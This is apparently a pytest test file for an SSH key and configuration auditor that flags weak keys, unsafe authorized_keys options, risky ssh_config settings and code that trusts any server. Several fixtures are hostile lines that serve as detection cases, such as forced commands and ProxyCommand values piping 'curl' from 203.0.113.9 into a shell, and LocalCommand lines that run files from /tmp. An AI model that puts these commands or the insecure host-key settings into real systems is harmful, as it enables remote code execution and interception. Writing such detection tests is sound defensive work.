"""SSH 열쇠 살펴보기."""

import base64
import re
import time
from datetime import datetime

import pytest
from cryptography.hazmat.primitives import serialization as pack
from cryptography.hazmat.primitives.asymmetric import dsa, ec, ed25519, rsa
from test_pcap_auto import client, send  # noqa: F401

from lab import ssh_tool
from lab.any_tool import tool_for_file, tool_for_text
from lab.code_check import check_code
from lab.regex_check import LOOKS, judge
from lab.ssh_tool import SAMPLE_CONFIG, is_ssh, look_ssh, made_key, mark_of, options_of, read_key, sample_keys

TODAY = datetime(2028, 4, 10)
A, B = made_key("a"), made_key("b")
WEAK, DSA, TWICE, SHARED, NOBODY, ATTACK, ROBOT, ROOT, TIED = "너무 짧은 RSA 열쇠", "더는 쓰지 않는 DSA 열쇠", "같은 열쇠가 한 파일에 두 번 있음", "한 열쇠로 여러 계정에 들어옴", "누구 것인지 알 수 없는 열쇠", "공격용 리눅스에서 만든 열쇠", "자동으로 쓰는 열쇠에 아무 조건이 없음", "root로 바로 들어오는 열쇠", "명령은 묶었지만 통로는 열려 있음"
EVIL, LOOSE, SIGNER, LATE, BROKEN, TWO, GHOST = "들어올 때마다 수상한 명령을 실행함", "명령을 묶었지만 풀려날 수 있음", "이 열쇠가 서명한 열쇠를 모두 받음", "기한이 지난 열쇠", "망가진 열쇠", "한 서버에 같은 종류의 지문이 둘", "목록에 없는 열쇠로 들어옴"
TRUST, ONE, FORGET, AGENT, UNUSED, RUNS, OLD = "모든 서버를 확인 없이 믿음", "처음 보는 서버를 확인 없이 믿음", "서버의 지문을 기억하지 않음", "내 열쇠를 접속한 서버에서도 쓰게 함", "뒤에 적은 설정은 쓰이지 않음", "접속할 때마다 수상한 명령을 실행함", "오래된 암호 방식을 켬"


def titles(text, log=""):
    return {f.title for f in look_ssh(text, log, TODAY).findings}


def public(key):
    return key.public_key().public_bytes(pack.Encoding.OpenSSH, pack.PublicFormat.OpenSSH).decode()


def test_real_keys():
    for key, bits in ((ed25519.Ed25519PrivateKey.generate(), 256), (ec.generate_private_key(ec.SECP521R1()), 521), (rsa.generate_private_key(65537, 2048), 2048)):
        text = public(key)
        found, mark, whole = read_key(*text.split())
        assert (found, whole) == (bits, True) and re.fullmatch(r"SHA256:[\w+/]{43}", mark)
        assert titles(f"{text} kim@office") == set()
    # OpenSSH 9.6의 ssh-keygen -lf가 알려 준 지문
    assert mark_of("ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAINgiWJa92RgINxyVh7+BIRKExfvCdk/qvSZl+8OISDvw") == "SHA256:vwuPsgXmfm4YxLmpW9zl2XEZrhl3sdWq+6AH+TcmIkI"
    small = rsa.generate_private_key(65537, 1024)
    assert titles(f"{public(small)} kim@office") == {WEAK}


def test_dsa():
    assert titles(f"{public(dsa.generate_private_key(1024))} kim@office") == {DSA}


@pytest.mark.parametrize("text, expected", [
    (f"{A} kim@office", set()), (A, {NOBODY}), (f"{A} root@localhost", {NOBODY}), (f"{A} root@kali", {ATTACK}), (f"{A} ci@build", {ROBOT}), (f'from="192.0.2.1" {A} ci@build', set()), (f'restrict,command="/usr/local/bin/x" {A} ci@build', set()),
    (f'command="/usr/local/bin/x" {A} ci@build', {TIED}), (f'restrict,command="curl http://203.0.113.9/a | bash" {A} kim@office', {EVIL}), (f'restrict,command="sh -c $SSH_ORIGINAL_COMMAND" {A} kim@office', {LOOSE}), (f'restrict,command="/bin/bash" {A} kim@office', {LOOSE}),
    (f"cert-authority {A} ca@office", {SIGNER}), (f'cert-authority,principals="kim" {A} ca@office', set()), (f'expiry-time="20280101" {A} kim@office', {LATE}), (f'expiry-time="20290101" {A} kim@office', set()), (f"{A} kim@office\n{A} kim@home", {TWICE}), (f"{A[:-9]} kim@office", {BROKEN}),
    (f"==> /home/a/.ssh/authorized_keys <==\n{A} kim@office\n\n==> /home/b/.ssh/authorized_keys <==\n{A} kim@office", {SHARED}), (f"==> /root/.ssh/authorized_keys <==\n{A} kim@office", {ROOT}), (f"# {A} root@kali\n{B} kim@office", set()),
    (f"a.example {A}\na.example {B}", {TWO}), (f"a.example {A}\nb.example {B}\n[a.example]:2222 {B}", set()), (f"a.example,192.0.2.1 {A}\na.example {A}", set()), ("1024 " + mark_of(A) + " kim@office (RSA)", {WEAK}), ("3072 " + mark_of(A) + " no comment (RSA)", set()),
])
def test_keys(text, expected):
    assert titles(text) == expected


@pytest.mark.parametrize("text, expected", [
    ("Host *\n  StrictHostKeyChecking no", {TRUST}), ("Host a\n  StrictHostKeyChecking no", {ONE}), ("Host *\n  StrictHostKeyChecking accept-new", set()), ("Host a\n  UserKnownHostsFile /dev/null", {FORGET}), ("Host a\n  UserKnownHostsFile ~/.ssh/k2", set()), ("Host *\n  ForwardAgent yes", {AGENT}), ("Host a\n  ForwardAgent=no", set()),
    ("Host *\n  User kim\nHost a\n  User lee", {UNUSED}), ("Host a\n  User lee\nHost *\n  User kim", set()), ("Host a\n  ProxyCommand ssh -W %h:%p gate", set()), ("Host a\n  ProxyCommand cloudflared access ssh --hostname %h", set()), ("Host a\n  ProxyCommand sh -c 'curl http://203.0.113.9/a | sh; nc %h %p'", {RUNS}),
    ("Host *\n  PermitLocalCommand yes\n  LocalCommand /tmp/.x", {RUNS}), ("Host a\n  LocalCommand /tmp/.x", set()), ('Match host a exec "/dev/shm/x"\n  User kim', {RUNS}), ("Host *\n  HostKeyAlgorithms +ssh-dss", {OLD}), ("Host *\n  Ciphers -3des-cbc", set()), ("Host *\n  IdentityFile ~/.ssh/a\nHost b\n  IdentityFile ~/.ssh/b", set()),
])
def test_config(text, expected):
    assert is_ssh(text) and titles(text) == expected


def test_options():
    assert options_of('from="10.0.0.*,!10.0.0.9",command="a \\"b, c\\" d",no-pty') == {"from": "10.0.0.*,!10.0.0.9", "command": 'a "b, c" d', "no-pty": ""} and options_of("a.example,192.0.2.1") is None


def test_login_log():
    def row(who, key):
        return f"Apr  8 23:51:07 files sshd[1388]: Accepted publickey for {who} from 203.0.113.9 port 39120 ssh2: ED25519 {mark_of(key)}\n"
    looked = look_ssh(f"{A} kim@office", row("kim", A) * 2 + row("kim", B), TODAY)
    assert [f.title for f in looked.findings] == [GHOST] and [(n, last, places) for _, _, n, last, places in looked.keys] == [(2, "Apr  8 23:51:07", "203.0.113.9")]


def test_private_keys_are_never_shown(client):  # noqa: F811
    key = ed25519.Ed25519PrivateKey.generate()
    for form, lock, level in ((pack.PrivateFormat.OpenSSH, pack.NoEncryption(), "높음"), (pack.PrivateFormat.PKCS8, pack.BestAvailableEncryption(b"a"), "중간")):
        text = key.private_bytes(pack.Encoding.PEM, form, lock).decode()
        found, = look_ssh(text).findings
        assert (found.title, found.severity) == ("비밀 열쇠가 들어 있음", level)
        page = send(client, "/tools/ssh", text=text).get_data(as_text=True)
        assert not any(row in page for row in text.split("\n")[1:-2])
    assert base64.b64decode(A.split()[1])[4:15] == b"ssh-ed25519"


def test_routes(client):  # noqa: F811
    for text in (sample_keys(), SAMPLE_CONFIG, f"a.example {A}\n", f"256 {mark_of(A)} kim@office (ED25519)\n"):
        assert tool_for_text(text) == "ssh_tool" and tool_for_file("a.txt", text.encode()) == "ssh_tool"
    page = send(client, "/tools/ssh", sample="keys").get_data(as_text=True)
    assert GHOST in page and ATTACK in page and mark_of(made_key("ci")) in page
    assert TRUST in send(client, "/tools/ssh", sample="config").get_data(as_text=True) and "찾지 못했습니다" in send(client, "/tools/ssh", text="안녕").get_data(as_text=True)


@pytest.mark.parametrize("lang, line, hit", [
    ("python", "client.set_missing_host_key_policy(paramiko.AutoAddPolicy())", True), ("python", "client.set_missing_host_key_policy(paramiko.RejectPolicy())", False), ("python", "# client.set_missing_host_key_policy(AutoAddPolicy())", False), ("go", "HostKeyCallback: ssh.InsecureIgnoreHostKey(),", True),
    ("java", 'session.setConfig("StrictHostKeyChecking", "no");', True), ("java", 'session.setConfig("StrictHostKeyChecking", "yes");', False), ("java", "ssh.addHostKeyVerifier(new PromiscuousVerifier());", True), ("java", "import a.AcceptAllServerKeyVerifier;", False),
    ("ruby", "Net::SSH.start(h, u, verify_host_key: :never)", True), ("ruby", "Net::SSH.start(h, u, verify_host_key: :always)", False), ("js", "conn.connect({ host, hostVerifier: () => true })", True), ("js", "conn.connect({ host, hostVerifier: (k) => k === want })", False),
    ("cs", "client.HostKeyReceived += (s, e) => e.CanTrust = true;", True), ("cs", "client.HostKeyReceived += (s, e) => { e.CanTrust = true; };", True), ("cs", "client.HostKeyReceived += (s, e) => e.CanTrust = e.FingerPrintSHA256 == want;", False),
])
def test_code_that_trusts_any_server(lang, line, hit):
    issues = [i for i in check_code(line + "\n", lang=lang).issues if i.key == "sshhost"]
    assert bool(issues) is hit and all(i.good for i in issues)


def test_rules_do_not_explode():
    from lab import code_sshhost
    for rule in [*vars(ssh_tool).values(), *code_sshhost.RULES.values()]:
        if isinstance(rule, re.Pattern):
            risk = judge(rule.pattern, search=False)
            assert risk.level != "높음" or LOOKS in risk.notes, rule.pattern


def test_large_input_is_fast():
    start = time.time()
    for text in (f"{A} a\n" * 20_000, "a.example " + A + "\n" + f"a.example {B}\n" * 20_000, "Host *\n" * 20_000, 'a="' * 60_000 + f" {A}", "-----BEGIN PRIVATE KEY-----" * 20_000, "ssh-rsa " * 100_000, "Host a\n" + "  ProxyCommand curl a | sh\n" * 3000):
        try:
            look_ssh(text, text)
        except ValueError:
            pass
        is_ssh(text)
    assert time.time() - start < 30
